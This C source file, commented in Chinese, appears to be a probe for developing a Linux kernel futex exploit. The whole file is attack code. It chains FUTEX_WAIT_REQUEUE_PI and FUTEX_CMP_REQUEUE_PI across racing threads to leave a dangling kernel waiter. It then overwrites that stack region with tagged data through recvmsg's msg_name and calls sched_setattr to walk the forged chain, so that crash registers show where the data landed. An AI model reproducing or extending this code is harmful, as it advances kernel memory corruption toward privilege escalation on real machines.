/* rm_probe.c — 测 recvmsg 的 msg_name 栈落点（Y76s）
 * 让对端绑定到一个地址，路径字节填 0x11/0x22/0x33/0x44/0x55/0x66 的 8 字节块，
 * 在 waiter 线程里 recvmsg，触发链，从崩溃寄存器反推落点。
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <sys/select.h>
#include <linux/futex.h>
#include <time.h>

#define NFDS 320
static volatile uint32_t *f_target,*f_wait,*f_chain;
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk, waiter_tid, forged;
static int rfd = -1, sfd = -1;
static struct sockaddr_un peer;
static socklen_t peerlen;

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t r,d,p; };

static void do_recvmsg(void){
  char b[8];
  /* 打标签：每个字段一个唯一值 */
  struct iovec iov[2];
  iov[0].iov_base = (void *)0x1111111111111111ULL;
  iov[0].iov_len  = (size_t)0x2222222222222222ULL;
  iov[1].iov_base = (void *)0x3333333333333333ULL;
  iov[1].iov_len  = (size_t)0x4444444444444444ULL;
  struct sockaddr_storage ss;
  struct msghdr m; memset(&m,0,sizeof m);
  m.msg_iov=iov; m.msg_iovlen=2;
  m.msg_name=&ss; m.msg_namelen=sizeof ss;
  m.msg_controllen = (size_t)0x5555555555555555ULL;
  recvmsg(rfd, &m, MSG_DONTWAIT);
}
static void *waiter_thread(void *x){(void)x;
  waiter_tid=gettid();
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=3;
  waiter_waiting=1;
  fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: futex returned\n"); fflush(stdout);
  while(!done_edeadlk){ for(volatile int i=0;i<20000;i++); }
  do_recvmsg();            /* ★ 用 msg_name 写栈 */
  forged=1;
  while(1){ for(volatile int i=0;i<20000;i++); }
  return NULL;
}
static void *owner_thread(void *x){(void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  return NULL;
}
int main(void){
  setvbuf(stdout,NULL,_IONBF,0);
  /* 接收端 */
  rfd = socket(AF_UNIX, SOCK_DGRAM, 0);
  struct sockaddr_un me; memset(&me,0,sizeof me); me.sun_family=AF_UNIX;
  memcpy(me.sun_path,"\0rmprobe_recv",13);
  if (bind(rfd,(struct sockaddr*)&me, sizeof(sa_family_t)+13) < 0) { perror("bind recv"); return 1; }
  /* 发送端：绑定到带模式的地址 */
  sfd = socket(AF_UNIX, SOCK_DGRAM, 0);
  memset(&peer,0,sizeof peer); peer.sun_family=AF_UNIX;
  peer.sun_path[0]=0;                       /* abstract */
  /* 每 8 字节块填唯一值 0xdeadbeef00000000+k（小端），k = 字节偏移/8 */
  {
    unsigned char *base = (unsigned char *)peer.sun_path;   /* sun_path[0] 是 abstract 的 NUL */
    for (int off = 0; off + 8 <= 108; off += 8) {
      unsigned long long v = 0xdeadbeef00000000ULL + (unsigned)(off/8);
      for (int j = 0; j < 8; j++) base[off + j] = (unsigned char)(v >> (8*j));
    }
  }
  peerlen = sizeof(sa_family_t) + 100;
  if (bind(sfd,(struct sockaddr*)&peer, peerlen) < 0) { perror("bind send"); return 1; }
  if (sendto(sfd,"x",1,0,(struct sockaddr*)&me, sizeof(sa_family_t)+13) < 0) { perror("sendto"); return 1; }
  printf("sockets ready\n"); fflush(stdout);

  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done_edeadlk=1;
  { int w=0; while(!forged && w<6000){ usleep(1000); w++; } }
  printf("forged=%d\n",forged); fflush(stdout);
  usleep(300000);
  struct sched_attr_k at;
  for(int i=0;i<3;i++){
    memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
    at.sched_nice=(i%2)?-5:5; errno=0;
    long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
    printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno); fflush(stdout);
  }
  printf("SURVIVED\n"); fflush(stdout);
  sleep(2);
  return 0;
}
